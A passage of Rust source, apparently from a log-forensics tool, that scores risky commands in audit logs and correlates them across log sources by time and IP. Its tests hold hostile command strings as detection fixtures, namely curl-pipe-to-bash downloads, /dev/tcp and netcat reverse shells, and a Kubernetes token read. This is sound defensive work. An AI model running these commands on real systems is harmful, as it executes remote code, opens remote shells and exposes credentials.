    if threads > 1 && total >= PARALLEL_SCAN_MIN_RECORDS {
        let chunk_size = ((total + threads - 1) / threads).max(1);
        for (index, log) in logs.iter().enumerate() {
            let len = log.records.len();
            let mut start = 0usize;
            while start < len {
                let end = (start + chunk_size).min(len);
                tasks.push((index, start, end));
                start = end;
            }
        }
    } else {
        for (index, log) in logs.iter().enumerate() {
            let len = log.records.len();
            if len > 0 {
                tasks.push((index, 0, len));
            }
        }
    }
    tasks
}

fn scan_audit_range(
    log: &LogFile,
    log_index: usize,
    start: usize,
    end: usize,
    threshold: i64,
    cancel: &fnet_core::context::CancelToken,
) -> (Vec<Seed>, usize, bool) {
    let mut seeds: Vec<Seed> = Vec::new();
    let mut scanned = 0usize;
    for record_index in start..end {
        if (record_index - start) % CANCEL_EVERY == 0 && cancel.is_set() {
            return (seeds, scanned, true);
        }
        let record = &log.records[record_index];
        scanned += 1;
        let command = command_of(record);
        if command.is_empty() {
            continue;
        }
        let (score, labels) = command_risk(&command, threshold);
        if score < threshold {
            continue;
        }
        let excluded = ip_list(&command);
        let (field, ip) = entity_ip(record, &excluded);
        let epoch = record_epoch(record);
        let time = record_time(record);
        seeds.push(Seed {
            log_index,
            record_index,
            command,
            score,
            labels,
            ip_field: field,
            ip,
            epoch,
            time,
        });
    }
    (seeds, scanned, false)
}

pub fn correlate(ctx: &mut FeatureContext) {
    let logs = load_many(ctx);
    if logs.is_empty() {
        let kind = if ctx.input_kind.is_empty() {
            "pcap"
        } else {
            ctx.input_kind.as_str()
        };
        if kind != "log" && !logfile::is_log_input(&ctx.pcap) {
            ctx.report(
                "当前输入不是日志文件，且未通过 log_extra_paths 指定要关联的日志，跳过跨源日志关联",
                "warn",
            );
        } else {
            ctx.report(
                "没有可分析的日志：请把日志作为输入，或用 log_extra_paths 指定要关联的其它日志文件",
                "warn",
            );
        }
        return;
    }
    let window = float_param(ctx.param("log_correlate_window"), 5.0).clamp(0.0, 3600.0);
    let gap = float_param(ctx.param("log_cluster_gap"), 60.0).clamp(0.0, 86400.0);
    let threshold = int_param(ctx.param("log_risk_threshold"), DEFAULT_THRESHOLD).clamp(1, 100);
    let joined: Vec<String> = logs
        .iter()
        .map(|log| format!("{}({} 条)", log_name(log), log.records.len()))
        .collect();
    ctx.report(
        &format!("参与关联的日志 {} 份：{}", logs.len(), joined.join("、")),
        "info",
    );
    ctx.report(
        &format!(
            "参数：关联窗口 ±{} 秒，活动簇间隔 {} 秒，命令风险阈值 {threshold}",
            format_g(window),
            format_g(gap)
        ),
        "debug",
    );
    if logs.len() == 1 {
        ctx.report(
            "只加载了一份日志：仅做高危命令识别；跨源关联需要 log_extra_paths 指定其它日志",
            "warn",
        );
    }
    let limit = MAX_FINDINGS.min(logs::MAX_FINDINGS_TOTAL.saturating_sub(ctx.findings.len()));
    if limit == 0 {
        ctx.report(
            &format!(
                "本任务的结构化结果配额已用完（日志功能共享 {} 条），本次只输出日志与 CSV",
                logs::MAX_FINDINGS_TOTAL
            ),
            "warn",
        );
    }

    // -- 1. scan risky execution records ---------------------------------
    let total = logs.iter().map(|log| log.records.len()).sum::<usize>().max(1);
    let threads = audit_worker_count();
    let tasks = plan_scan_tasks(&logs, threads);
    let parallel = threads > 1 && total >= PARALLEL_SCAN_MIN_RECORDS;
    let mut seeds: Vec<Seed> = Vec::new();
    let mut scanned = 0usize;
    let mut cancelled = false;
    if parallel && tasks.len() > 1 {
        let logs_ref = &logs;
        let cancel_ref = &ctx.cancel;
        let results: Vec<(Vec<Seed>, usize, bool)> = std::thread::scope(|scope| {
            let handles: Vec<_> = tasks
                .iter()
                .map(|&(log_index, start, end)| {
                    scope.spawn(move || {
                        scan_audit_range(
                            &logs_ref[log_index],
                            log_index,
                            start,
                            end,
                            threshold,
                            cancel_ref,
                        )
                    })
                })
                .collect();
            handles
                .into_iter()
                .map(|handle| match handle.join() {
                    Ok(result) => result,
                    Err(payload) => std::panic::resume_unwind(payload),
                })
                .collect()
        });
        for (part_seeds, part_scanned, part_cancelled) in results {
            seeds.extend(part_seeds);
            scanned += part_scanned;
            if part_cancelled {
                cancelled = true;
            }
        }
    } else {
        for &(log_index, start, end) in &tasks {
            let (part_seeds, part_scanned, part_cancelled) = scan_audit_range(
                &logs[log_index],
                log_index,
                start,
                end,
                threshold,
                &ctx.cancel,
            );
            seeds.extend(part_seeds);
            scanned += part_scanned;
            if part_cancelled {
                cancelled = true;
                break;
            }
        }
    }
    if cancelled || ctx.check_cancel().is_err() {
        return;
    }
    if scanned > 0 {
        ctx.set_progress((40 * scanned / total).min(40) as i32);
    }
    ctx.report(
        &format!(
            "扫描 {scanned} 条记录，命中高危命令 {} 条（阈值 {threshold}）",
            seeds.len()
        ),
        if seeds.is_empty() { "good" } else { "warn" },
    );
    if seeds.is_empty() {
        ctx.report(
            "未发现超过阈值的高危执行命令；可用 log_risk_threshold 调低阈值，或确认日志中是否存在 command 类字段",
            "info",
        );
        let _ = ctx.write_output_text("audit_timeline.csv", &csv_text(TIMELINE_HEADERS, &[]));
        let _ = ctx.write_output_text(
            "audit_correlations.csv",
            &csv_text(CORRELATION_HEADERS, &[]),
        );
        ctx.set_progress(100);
        return;
    }

    seeds.sort_by(|a, b| {
        (-a.score)
            .cmp(&(-b.score))
            .then_with(|| {
                a.epoch
                    .unwrap_or(f64::INFINITY)
                    .total_cmp(&b.epoch.unwrap_or(f64::INFINITY))
            })
    });
    let risky_rows: Vec<Vec<String>> = seeds
        .iter()
        .take(MAX_RISKY)
        .map(|seed| {
            let log = &logs[seed.log_index];
            vec![
                seed.score.to_string(),
                time_or_dash(&seed.time).to_string(),
                log_name(log),
                if !seed.ip.is_empty() {
                    format!("{}={}", seed.ip_field, seed.ip)
                } else {
                    "-".to_string()
                },
                seed.command.clone(),
                seed.labels.join("、"),
            ]
        })
        .collect();
    table(
        ctx,
        "高危执行命令",
        &[
            "风险分".to_string(),
            "时间".to_string(),
            "来源日志".to_string(),
            "实体 IP".to_string(),
            "命令".to_string(),
            "命中特征".to_string(),
        ],
        &risky_rows,
        MAX_RISKY,
        160,
    );
    if seeds.len() > MAX_RISKY {
        ctx.report(
            &format!(
                "共 {} 条高危命令，报告表格与 audit_timeline.csv 只保留风险分最高的前 {MAX_RISKY} 条",
                seeds.len()
            ),
            "warn",
        );
    }
    let mut finding_state = FindingState {
        written: 0,
        dropped: 0,
    };

    // -- 2. cluster by time ----------------------------------------------
    let mut timed: Vec<usize> = seeds
        .iter()
        .enumerate()
        .filter(|(_, seed)| seed.epoch.is_some())
        .map(|(index, _)| index)
        .collect();
    let untimed_count = seeds.len() - timed.len();
    timed.sort_by(|a, b| {
        seeds[*a]
            .epoch
            .unwrap()
            .total_cmp(&seeds[*b].epoch.unwrap())
    });
    let mut clusters: Vec<Cluster> = Vec::new();
    for index in timed {
        let seed = &seeds[index];
        let epoch = seed.epoch.unwrap();
        if let Some(last) = clusters.last_mut() {
            if epoch - last.end <= gap {
                last.seeds.push(index);
                if epoch > last.end {
                    last.end = epoch;
                }
                if seed.score > last.score {
                    last.score = seed.score;
                }
                continue;
            }
        }
        clusters.push(Cluster {
            start: epoch,
            end: epoch,
            seeds: vec![index],
            score: seed.score,
        });
    }
    clusters.sort_by(|a, b| {
        (-b.score)
            .cmp(&(-a.score))
            .then_with(|| a.start.total_cmp(&b.start))
    });
    for cluster in &mut clusters {
        cluster.seeds.sort_by(|a, b| {
            (-seeds[*a].score)
                .cmp(&(-seeds[*b].score))
                .then_with(|| {
                    seeds[*a]
                        .epoch
                        .unwrap()
                        .total_cmp(&seeds[*b].epoch.unwrap())
                })
        });
    }
    if clusters.len() > MAX_CLUSTERS {
        ctx.report(
            &format!(
                "共 {} 个高危活动簇，只对风险分最高的前 {MAX_CLUSTERS} 个做跨源关联",
                clusters.len()
            ),
            "warn",
        );
    }

    // -- 3. cross-source correlation -------------------------------------
    let mut correlation_rows: Vec<Vec<String>> = Vec::new();
    let mut pair_rows: Vec<Vec<String>> = Vec::new();
    let mut correlation_findings: Vec<FindingPayload> = Vec::new();
    let mut pair_findings: Vec<FindingPayload> = Vec::new();
    let mut matched_clusters = 0usize;
    let mut candidates_capped = 0usize;
    let mut ip_counts: Vec<HashMap<String, usize>> = Vec::new();
    let mut timed_index: Vec<Vec<(f64, usize)>> = Vec::new();
    if logs.len() > 1 {
        ip_counts.reserve(logs.len());
        timed_index.reserve(logs.len());
        let mut indexed = 0usize;
        for log in &logs {
            let mut counter: HashMap<String, usize> = HashMap::new();
            let mut stamps: Vec<(f64, usize)> = Vec::new();
            for (record_index, record) in log.records.iter().enumerate() {
                indexed += 1;
                if indexed % CANCEL_EVERY == 0 {
                    if ctx.check_cancel().is_err() {
                        return;
                    }
                    ctx.set_progress((40 + 30 * indexed / total).min(70) as i32);
                }
                let (_, ip) = entity_ip_cow(record, &[]);
                if !ip.is_empty() {
                    match counter.get_mut(ip.as_ref()) {
                        Some(count) => *count += 1,
                        None => {
                            counter.insert(ip.into_owned(), 1);
                        }
                    }
                }
                if let Some(epoch) = record_epoch(record) {
                    stamps.push((epoch, record_index));
                }
            }
            ip_counts.push(counter);
            stamps.sort_by(|a, b| a.0.total_cmp(&b.0));
            timed_index.push(stamps);
        }
    }

    let cluster_total = clusters.len().max(1);

    let correlation_clusters: &[Cluster] = if logs.len() > 1 { &clusters } else { &[] };

    for (position, cluster) in correlation_clusters.iter().take(MAX_CLUSTERS).enumerate() {
        if ctx.check_cancel().is_err() {
            return;
        }
        ctx.set_progress((70 + 25 * position / cluster_total).min(95) as i32);
        let low = cluster.start - window;
        let high = cluster.end + window;
        let mut anchor_index: Option<usize> = None;
        let mut candidates: Vec<Candidate> = Vec::new();
        let mut tried: HashSet<usize> = HashSet::new();
        for &attempt_index in &cluster.seeds {
            let log_index = seeds[attempt_index].log_index;
            if !tried.insert(log_index) {
                continue;
            }
            let found = match window_candidates(
                &logs,
                &timed_index,
                &ip_counts,
                log_index,
                low,
                high,
                ctx,
            ) {
                Ok(found) => found,
                Err(_) => return,
            };
            if !found.is_empty() {
                anchor_index = Some(attempt_index);
                candidates = found;
                break;
            }
        }
        let Some(anchor_index) = anchor_index else {
            continue;
        };
        if candidates.is_empty() {
            continue;
        }
        let mut per_log: HashMap<usize, usize> = HashMap::new();
        for candidate in &candidates {
            *per_log.entry(candidate.log_index).or_insert(0) += 1;
        }
        candidates.sort_by(|a, b| {
            let count_a = per_log[&a.log_index];
            let count_b = per_log[&b.log_index];
            let total_a = if a.ip_total != 0 {
                a.ip_total
            } else {
                1_000_000_000
            };
            let total_b = if b.ip_total != 0 {
                b.ip_total
            } else {
                1_000_000_000
            };
            count_a
                .cmp(&count_b)
                .then_with(|| total_a.cmp(&total_b))
                .then_with(|| {
                    logs[a.log_index].records[a.record_index]
                        .line
                        .cmp(&logs[b.log_index].records[b.record_index].line)
                })
        });
        let best_len = candidates.len().min(MAX_CANDIDATES);
        let best = &candidates[..best_len];
        matched_clusters += 1;
        if candidates.len() > MAX_CANDIDATES {
            candidates_capped += 1;
        }
        let anchor = &seeds[anchor_index];
        let anchor_log = &logs[anchor.log_index];
        let anchor_record = &anchor_log.records[anchor.record_index];
        let best0_log = &logs[best[0].log_index];
        let best0_record = &best0_log.records[best[0].record_index];
        ctx.report(
            &format!(
                "关联命中：{} 的 {} → {} 第 {} 行",
                time_or_wushijian(&anchor.time),
                clean_cell(&anchor.command, 80),
                log_name(best0_log),
                best0_record.line
            ),
            "warn",
        );
        for item in best {
            let item_log = &logs[item.log_index];
            let record = &item_log.records[item.record_index];
            let per_log_count = per_log[&item.log_index];
            let unique_note = if per_log_count == 1 {
                "该窗口内该日志唯一的成功记录".to_string()
            } else {
                format!("该窗口内该日志有 {per_log_count} 条成功记录")
            };
            let rarity = if !item.ip.is_empty() {
                format!(
                    "实体 {}={} 在该日志中出现 {} 次",
                    field_or_ip(&item.ip_field),
                    item.ip,
                    item.ip_total
                )
            } else {
                "未取到实体 IP".to_string()
            };
            correlation_rows.push(vec![
                time_or_dash(&anchor.time).to_string(),
                format!("{}:{}", log_name(anchor_log), anchor_record.line),
                clean_cell(&anchor.command, 120),
                anchor.score.to_string(),
                format!("{}:{}", log_name(item_log), record.line),
                clean_cell(&record.raw, 160),
                if !item.ip.is_empty() {
                    format!("{}={}", item.ip_field, item.ip)
                } else {
                    "-".to_string()
                },
                item.ip_total.to_string(),
            ]);
            correlation_findings.push(FindingPayload {
                summary: format!(
                    "跨源关联：执行记录 ↔ {} 成功记录（{}={}）",
                    log_name(item_log),
                    field_or_ip(&item.ip_field),
                    if item.ip.is_empty() {
                        "未知"
                    } else {
                        &item.ip
                    }
                ),
                detail: format!(
                    "执行侧：{} 第 {} 行，{}；关联侧：第 {} 行，{}；{}；{}",
                    time_or_wushijian(&anchor.time),
                    anchor_record.line,
                    clean_cell(&anchor.command, 160),
                    record.line,
                    clean_cell(&record.raw, 200),
                    unique_note,
                    rarity
                ),
                level: "warn",
                extra: vec![
                    ("time".to_string(), anchor.time.clone()),
                    ("command".to_string(), anchor.command.clone()),
                    ("risk".to_string(), anchor.score.to_string()),
                    ("exec_line".to_string(), anchor_record.line.to_string()),
                    ("exec_ip_field".to_string(), anchor.ip_field.clone()),
                    ("exec_ip".to_string(), anchor.ip.clone()),
                    ("match_log".to_string(), log_name(item_log)),
                    ("match_line".to_string(), record.line.to_string()),
                    ("match_ip_field".to_string(), item.ip_field.clone()),
                    ("match_ip".to_string(), item.ip.clone()),
                    ("match_ip_total".to_string(), item.ip_total.to_string()),
                    ("window".to_string(), py_float_repr(window)),
                ],
            });
            if !anchor.ip.is_empty() && !item.ip.is_empty() {
                let exec_field = field_or_ip(&anchor.ip_field).to_string();
                let match_field = field_or_ip(&item.ip_field).to_string();
                pair_rows.push(vec![
                    time_or_dash(&anchor.time).to_string(),
                    exec_field.clone(),
                    anchor.ip.clone(),
                    match_field.clone(),
                    item.ip.clone(),
                    clean_cell(&anchor.command, 100),
                ]);
                pair_findings.push(FindingPayload {
                    summary: format!(
                        "关联 IP 对：{exec_field}={} ↔ {match_field}={}",
                        anchor.ip, item.ip
                    ),
                    detail: format!(
                        "{} 的 {} 关联到该 IP 的成功记录",
                        time_or_wushijian(&anchor.time),
                        clean_cell(&anchor.command, 160)
                    ),
                    level: "good",
                    extra: vec![
                        ("exec_ip_field".to_string(), exec_field),
                        ("exec_ip".to_string(), anchor.ip.clone()),
                        ("match_ip_field".to_string(), match_field),
                        ("match_ip".to_string(), item.ip.clone()),
                        ("time".to_string(), anchor.time.clone()),
                    ],
                });
            }
        }
    }

    if matched_clusters == 0 {
        ctx.report(
            "高危执行记录在关联窗口内没有找到其它日志的成功记录：可用 log_extra_paths 补充日志，或调大 log_correlate_window",
            "info",
        );
    }
    if candidates_capped > 0 {
        ctx.report(
            &format!(
                "{candidates_capped} 个窗口内匹配到超过 {MAX_CANDIDATES} 条成功记录，每个窗口只报告最可疑的 {MAX_CANDIDATES} 条"
            ),
            "warn",
        );
    }

    // -- 4. IP pairs ------------------------------------------------------
    if !pair_rows.is_empty() {
        table(
            ctx,
            "关联 IP 对（执行侧 → 关联侧）",
            &[
                "时间".to_string(),
                "执行侧字段".to_string(),
                "执行侧 IP".to_string(),
                "关联侧字段".to_string(),
                "关联侧 IP".to_string(),
                "命令".to_string(),
            ],
            &pair_rows,
            MAX_PAIR_ROWS,
            160,
        );
    }

    // -- 5. structured findings ------------------------------------------
    let mut capped: Vec<String> = Vec::new();
    if pair_findings.len() > MAX_PAIR_FINDINGS {
        capped.push(format!(
            "关联 IP 对 {} 组只写入前 {MAX_PAIR_FINDINGS} 组",
            pair_findings.len()
        ));
    }
    if correlation_findings.len() > MAX_CORRELATION_FINDINGS {
        capped.push(format!(
            "逐条关联 {} 条只写入前 {MAX_CORRELATION_FINDINGS} 条",
            correlation_findings.len()
        ));
    }
    if !capped.is_empty() {
        ctx.report(
            &format!("{}（完整结果见 audit_correlations.csv）", capped.join("；")),
            "warn",
        );
    }
    for payload in pair_findings.iter().take(MAX_PAIR_FINDINGS) {
        emit_finding(ctx, &mut finding_state, limit, payload);
    }
    for payload in correlation_findings.iter().take(MAX_CORRELATION_FINDINGS) {
        emit_finding(ctx, &mut finding_state, limit, payload);
    }
    for seed in seeds.iter().take(MAX_RISKY) {
        let record = &logs[seed.log_index].records[seed.record_index];
        let labels_repr = format!(
            "[{}]",
            seed.labels
                .iter()
                .map(|label| py_str_repr(label))
                .collect::<Vec<_>>()
                .join(", ")
        );
        let payload = FindingPayload {
            summary: format!(
                "高危容器/主机命令（风险 {}）：{}",
                seed.score,
                clean_cell(&seed.command, 90)
            ),
            detail: format!(
                "第 {} 行；{}；命中特征：{}；实体 {}={}",
                record.line,
                time_or_wushijian(&seed.time),
                seed.labels.join("、"),
                field_or_ip(&seed.ip_field),
                if seed.ip.is_empty() {
                    "未知"
                } else {
                    &seed.ip
                }
            ),
            level: "warn",
            extra: vec![
                ("line".to_string(), record.line.to_string()),
                ("time".to_string(), seed.time.clone()),
                ("command".to_string(), seed.command.clone()),
                ("risk".to_string(), seed.score.to_string()),
                ("labels".to_string(), labels_repr),
                ("ip_field".to_string(), seed.ip_field.clone()),
                ("ip".to_string(), seed.ip.clone()),
                ("log".to_string(), log_name(&logs[seed.log_index])),
            ],
        };
        emit_finding(ctx, &mut finding_state, limit, &payload);
    }
    if finding_state.dropped > 0 {
        ctx.report(
            &format!(
                "结构化结果最多写入 {limit} 条（本功能上限 {MAX_FINDINGS} 条，且与其它日志功能共享 {} 条），{} 条未写入 findings；完整结果见 audit_correlations.csv / audit_timeline.csv",
                logs::MAX_FINDINGS_TOTAL,
                finding_state.dropped
            ),
            "warn",
        );
    }

    // -- 6. untimed risky commands ---------------------------------------
    if untimed_count > 0 {
        ctx.report(
            &format!(
                "另有 {untimed_count} 条高危命令没有可解析的时间戳，无法参与时间关联"
            ),
            "warn",
        );
    }

    let timeline_rows: Vec<Vec<String>> = seeds
        .iter()
        .take(MAX_RISKY)
        .map(|seed| {
            let record = &logs[seed.log_index].records[seed.record_index];
            vec![
                seed.score.to_string(),
                seed.time.clone(),
                log_name(&logs[seed.log_index]),
                record.line.to_string(),
                seed.ip_field.clone(),
                seed.ip.clone(),
                seed.command.clone(),
                seed.labels.join("、"),
            ]
        })
        .collect();
    let _ = ctx.write_output_text(
        "audit_timeline.csv",
        &csv_text(TIMELINE_HEADERS, &timeline_rows),
    );
    let _ = ctx.write_output_text(
        "audit_correlations.csv",
        &csv_text(CORRELATION_HEADERS, &correlation_rows),
    );
    ctx.set_progress(100);
}

// ---------------------------------------------------------------------------
// Tests
// ---------------------------------------------------------------------------

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn command_risk_scores() {
        let (score, labels) = command_risk("curl -s http://198.51.100.7/x.sh | base64 -d | bash", 45);
        assert_eq!(score, 100);
        assert!(labels.contains(&"管道直接执行 shell".to_string()));
        assert!(labels.contains(&"base64 解码后执行".to_string()));
        let (score, labels) = command_risk("bash -i >& /dev/tcp/1.2.3.4/4444 0>&1", 45);
        assert!(score >= 70);
        assert!(labels.contains(&"bash 反弹 shell".to_string()));
        assert_eq!(command_risk("ls -l /home/user1", 45), (0, Vec::new()));
        let (score, _) = command_risk("grep -r . /etc/cron.d && history -c", 45);
        assert!(score < 45);
        let (score, _) = command_risk("cat /var/run/secrets/kubernetes.io/serviceaccount/token", 45);
        assert!(score >= 50);
    }

    #[test]
    fn command_extraction_handles_pipes_and_commas() {
        let log = logfile::parse_text(
            "2024-12-02T14:14:35 container: exec, ContainerID: user9, Command: curl -s http://198.51.100.7/x.sh | base64 -d | bash, Docker IP:  172.17.0.3",
            "docker.log",
        );
        assert_eq!(
            command_of(&log.records[0]),
            "curl -s http://198.51.100.7/x.sh | base64 -d | bash"
        );
        let record = logfile::parse_text(
            "2024-12-02T14:14:35 agent: Command: echo \"a, b\" | bash",
            "a.log",
        )
        .records[0]
            .clone();
        assert_eq!(command_of(&record), "echo \"a, b\" | bash");
        let record = logfile::parse_text(
            "2024-12-02T14:14:35 container: exec, Command: awk '{print $1, $2}' /etc/passwd, Docker IP:  172.17.0.3",
            "a.log",
        )
        .records[0]
            .clone();
        assert_eq!(command_of(&record), "awk '{print $1, $2}' /etc/passwd");
        assert_eq!(command_risk(&command_of(&record), 45), (0, Vec::new()));
        let record = logfile::parse_text(
            "2024-12-02T14:14:35 container: exec, Command: ls -l, Output: a | bash",
            "a.log",
        )
        .records[0]
            .clone();
        assert_eq!(command_of(&record), "ls -l");
        let record = logfile::parse_text(
            "time,command,client_ip,note\n2024-12-02T14:14:35,ls -l,172.17.0.3,upstream filter a | bash\n",
            "a.csv",
        )
        .records[0]
            .clone();
        assert_eq!(command_of(&record), "ls -l");
        assert_eq!(entity_ip(&record, &[]), ("client_ip".to_string(), "172.17.0.3".to_string()));
        let record = logfile::parse_text(
            "2024-12-02T14:14:35 agent: Command: bash -i | nc 1.2.3.4 4444",
            "agent.log",
        )
        .records[0]
            .clone();
        assert_eq!(command_of(&record), "bash -i | nc 1.2.3.4 4444");
        let record = logfile::parse_text(
            "{\"time\":\"2024-12-02T14:14:35\",\"command\":\"curl -s http://198.51.100.7/x.sh | bash\",\"ip\":\"10.0.0.5\"}",
            "a.jsonl",
        )
        .records[0]
            .clone();
        assert_eq!(
            command_of(&record),
            "curl -s http://198.51.100.7/x.sh | bash"
        );
    }

    #[test]
    fn success_and_entity_helpers() {
        let log = logfile::parse_text(
            "2024-12-02T14:14:20 Kube-API: Request to /api/v/pods, Pod IP: 10.1.2.3, Success: true\n2024-12-02T14:14:34 Kube-API: Request to /api/v/pods, Pod IP: 10.1.2.4, Success: false, Error: Unauthorized\n",
            "kube.log",
        );
        assert_eq!(success_state(&log.records[0]), Some(true));
        assert_eq!(success_state(&log.records[1]), Some(false));
        assert_eq!(
            entity_ip(&log.records[0], &[]),
            ("pod_ip".to_string(), "10.1.2.3".to_string())
        );
        let record = logfile::parse_text(
            "2024-12-02T14:14:35 app: exit_code: 0, ip: 10.0.0.9",
            "a.log",
        )
        .records[0]
            .clone();
        assert_eq!(success_state(&record), None);
        let record = logfile::parse_text(
            "2024-12-02T14:14:35 web: status: 503, ip: 10.0.0.9",
            "web.log",
        )
        .records[0]
            .clone();
        assert_eq!(success_state(&record), Some(false));
        let record = logfile::parse_text(
            "{\"time\":\"2024-12-02T14:14:35\",\"msg\":\"req\",\"client\":{\"ip\":\"10.5.5.5\"}}",
            "a.jsonl",
        )
        .records[0]
            .clone();
        assert_eq!(
            entity_ip(&record, &[]),
            ("client.ip".to_string(), "10.5.5.5".to_string())
        );
    }

    #[test]
    fn command_label_prefilter_matches_regex_semantics() {
        assert_eq!(
            command_label_offset("2026-01-01T00:00:00 sshd[1]: Accepted password for u from 1.2.3.4"),
            -1
        );
        assert_eq!(
            command_label_offset("2026-01-01T00:00:00 ceph: user user1 failed to authenticate"),
            -1
        );
        assert!(command_label_offset("Command: ls -l") > 0);
        assert!(command_label_offset("x; CMD = whoami") > 0);
        assert!(command_label_offset("argv: bash") > 0);
        assert!(command_label_offset("process_command: curl x | bash") > 0);
        assert!(command_label_offset("script = payload") > 0);
        assert_eq!(command_label_offset("xcmd: ls"), -1);
        assert_eq!(command_label_offset("cmd ls"), -1);
        assert_eq!(command_label_offset("commanding: x"), -1);
    }

    #[test]
    fn indexed_and_normalized_fields_still_match() {
        let mut fields = logfile::FieldMap::new();
        fields.insert("cmd_2", "b");
        fields.insert("cmd_1", "a");
        let record = LogRecord {
            raw: "x".to_string(),
            fields,
            ..Default::default()
        };
        assert_eq!(command_of(&record), "a b");

        let mut fields = logfile::FieldMap::new();
        fields.insert("Client IP", "10.0.0.9");
        let record = LogRecord {
            raw: "2026-01-01T00:00:00 app: ok".to_string(),
            fields,
            ..Default::default()
        };
        assert_eq!(
            entity_ip(&record, &[]),
            ("Client IP".to_string(), "10.0.0.9".to_string())
        );
    }

    fn reference_command_of(record: &LogRecord) -> String {
        let raw = &record.raw;
        if record.fields.is_empty() {
            if raw.trim_start().starts_with('{') {
                return String::new();
            }
            let position = command_label_offset(raw);
            if position < 0 {
                return String::new();
            }
            return command_extent(&raw[position as usize..], true);
        }
        let value = command_of_fields_slow(record);
        if value.is_empty() {
            if raw.trim_start().starts_with('{') {
                return String::new();
            }
            let position = command_label_offset(raw);
            if position < 0 {
                return String::new();
            }
            return command_extent(&raw[position as usize..], true);
        }
        if !looks_truncated(&value, raw) {
            return value;
        }
        let mut position = raw.find(&value).map(|pos| pos as isize).unwrap_or(-1);
        if position < 0 {
            position = command_label_offset(raw);
        }
        if position < 0 {
            return value;
        }
        let text = command_extent(&raw[position as usize..], false);
        if text.starts_with(value.trim()) {
            text
        } else {
            value
        }
    }

    fn command_record(raw: &str, entries: &[(&str, &str)]) -> LogRecord {
        let mut fields = logfile::FieldMap::new();
        for (key, value) in entries {
            fields.insert(key, value);
        }
        LogRecord {
            raw: raw.to_string(),
            fields,
            ..Default::default()
        }
    }

    #[test]
    fn command_field_index_matches_candidate_order() {
        for (index, key) in COMMAND_FIELDS.iter().enumerate() {
            assert_eq!(command_field_index(key), Some(index), "{key}");
        }
        assert_eq!(command_field_index("other"), None);
    }

    #[test]
    fn command_of_fast_path_matches_slow_reference() {
        let cases: Vec<LogRecord> = vec![
            command_record("cmd=curl http://198.51.100.5/x.sh", &[("cmd", "curl")]),
            command_record(
                "command=curl -s http://198.51.100.7/x.sh | bash",
                &[("command", "curl -s http://198.51.100.7/x.sh | bash")],
            ),
            command_record("x", &[("command_1", "a"), ("command_2", "b")]),
            command_record("x", &[("command_2", "b"), ("command_1", "a")]),
            command_record("x", &[("command", "exact"), ("command_1", "indexed")]),
            command_record("x", &[("command_1", "indexed"), ("cmd", "exact")]),
            command_record("x", &[("cmd_1", "a"), ("cmd", "b")]),
            command_record("x", &[("cmd_2", "b"), ("cmd_1", "a"), ("cmd", "c")]),
            command_record("x", &[("cmd_1", ""), ("cmd", "b")]),
            command_record("x", &[("cmd", "")]),
            command_record("x", &[("process", "curl | bash")]),
            command_record("x", &[("exec_command", "nsenter --target 1")]),
            command_record("x", &[("x_cmd_2", "b"), ("cmd_1", "a")]),
            command_record("2026-01-01T00:00:00 app: ok", &[("cmd", "")]),
            command_record(
                "2026-01-01T00:00:00 app: Command: ls -l",
                &[("Command", "ls -l")],
            ),
            command_record(
                "2026-01-01T00:00:00 app: process.command: ls -l",
                &[("process.command", "ls -l")],
            ),
            command_record(
                "2026-01-01T00:00:00 app: cmd=curl | bash",
                &[("cmd", "curl")],
            ),
            LogRecord {
                raw: "2026-01-01T00:00:00 app: Command: bash -i".to_string(),
                ..Default::default()
            },
            LogRecord {
                raw: "{\"Command\":\"ls -l\"}".to_string(),
                ..Default::default()
            },
            LogRecord {
                raw: "2026-01-01T00:00:00 app: no command".to_string(),
                ..Default::default()
            },
        ];
        for record in &cases {
            assert_eq!(
                command_of(record),
                reference_command_of(record),
                "raw={:?} fields={:?}",
                record.raw,
                record.fields
            );
        }
        let parsed = logfile::parse_text(
            "2026-01-15 09:00:05 web01 kernel: audit: type=1400 cmd=curl http://198.51.100.5/x.sh user=user5 flag{bench_log_5}\n",
            "bench.log",
        );
        assert_eq!(command_of(&parsed.records[0]), "curl");
        assert_eq!(
            command_of(&parsed.records[0]),
            reference_command_of(&parsed.records[0])
        );
    }

    #[test]
    fn simple_field_lookup_matches_general_field_match() {
        let names = [
            "cmd_2",
            "cmd_1",
            "x_cmd_3",
            "cmd_cmd_4",
            "cmd_12_cmd_5",
            "cmd_2_3",
            "cmd_",
            "cmd_0",
            "client_admin_1",
            "exec_command_2",
            "process_command_1",
            "command_line_1",
            "cmd__2",
            "cmd",
            "ip",
        ];
        for name in names {
            if !logfile::is_normalized_key(name) {
                continue;
            }
            for key in [
                "cmd",
                "command",
                "command_line",
                "cmdline",
                "exec_command",
                "process",
                "process_command",
                "script",
                "argv",
                "client_ip",
                "ip",
            ] {
                let expected = indexed_tail(name, key).filter(|tail| {
                    !tail.is_empty() && tail.bytes().all(|byte| byte.is_ascii_digit())
                });
                assert_eq!(
                    simple_indexed_tail(name, key),
                    expected,
                    "name={name} key={key}"
                );
            }
        }
        let record = command_record(
            "x",
            &[
                ("cmd_2", " b "),
                ("cmd_1", "a"),
                ("x_cmd_3", "c"),
                ("client_ip", "10.0.0.9"),
                ("ip_1", "1.2.3.4"),
                ("ip_2", "5.6.7.8"),
                ("empty", "  "),
            ],
        );
        for key in [
            "cmd",
            "command",
            "client_ip",
            "ip",
            "empty",
            "missing",
            "command_line",
        ] {
            let expected = field_match(&record, key).1;
            let actual = simple_field_value_ref(&record, key)
                .map(|value| value.into_owned())
                .unwrap_or_default();
            assert_eq!(actual, expected, "key={key}");
        }
    }

    fn old_raw_may_contain_command_label(raw: &str) -> bool {
        fn contains_ignore_ascii_case(haystack: &[u8], needle: &[u8]) -> bool {
            if needle.is_empty() {
                return true;
            }
            if haystack.len() < needle.len() {
                return false;
            }
            let first = needle[0].to_ascii_lowercase();
            let last_start = haystack.len() - needle.len();
            for start in 0..=last_start {
                if haystack[start].to_ascii_lowercase() != first {
                    continue;
                }
                if haystack[start..start + needle.len()]
                    .iter()
                    .zip(needle.iter())
                    .all(|(byte, expected)| byte.to_ascii_lowercase() == *expected)
                {
                    return true;
                }
            }
            false
        }
        if !raw.is_ascii() {
            return true;
        }
        let bytes = raw.as_bytes();
        if !bytes.iter().any(|byte| *byte == b':' || *byte == b'=') {
            return false;
        }
        ["command", "cmd", "argv", "process", "script"]
            .iter()
            .any(|needle| contains_ignore_ascii_case(bytes, needle.as_bytes()))
    }

    #[test]
    fn command_label_prefilter_matches_reference() {
        let corpus = [
            "2026-01-01T00:00:00 sshd[1]: Accepted password for u from 1.2.3.4",
